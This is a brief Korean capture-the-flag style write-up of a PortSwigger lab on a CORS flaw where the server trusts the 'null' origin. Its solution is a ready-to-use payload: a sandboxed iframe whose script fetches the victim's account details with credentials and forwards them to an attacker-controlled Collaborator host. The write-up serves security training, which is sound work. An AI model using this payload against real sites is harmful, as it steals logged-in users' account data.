# null origin을 신뢰하는 CORS 취약점

- 원문: [Lab](https://portswigger.net/web-security/cors/lab-null-origin-whitelisted-attack)
- 난이도: 🟢 초급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

`null` origin을 신뢰. sandbox iframe으로 null origin을 만들어 탈취.

## 풀이

```
<iframe sandbox="allow-scripts allow-top-navigation allow-forms"
 srcdoc="<script>fetch('https://VICTIM/accountDetails',{credentials:'include'}).then(r=>r.text()).then(d=>top.location='https://COLLABORATOR/?'+d)</script>"></iframe>
```

## 포인트

- sandbox iframe은 Origin: null을 보낸다.
